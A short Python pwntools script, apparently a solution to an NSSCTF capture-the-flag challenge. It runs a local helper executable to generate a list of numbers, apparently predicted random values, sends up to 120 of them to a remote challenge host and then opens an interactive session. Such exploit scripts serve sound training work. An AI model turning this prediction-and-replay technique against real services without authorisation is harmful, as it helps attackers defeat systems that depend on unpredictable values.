from pwn import *
from ctypes import *
import time

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '27043')
recv_c = os.popen(r'D:\vs2022\vs2022的项目文件\Project\26_test4.exe').read()

print(recv_c)

nums = recv_c.strip().split('\n')

for i in range(min(120, len(nums))):
    if i < len(nums):
        payload = nums[i].strip()
        if payload and payload.isdigit():
            p.sendline(payload.encode())
    else:
        print("False :", len(nums))
        break

p.interactive()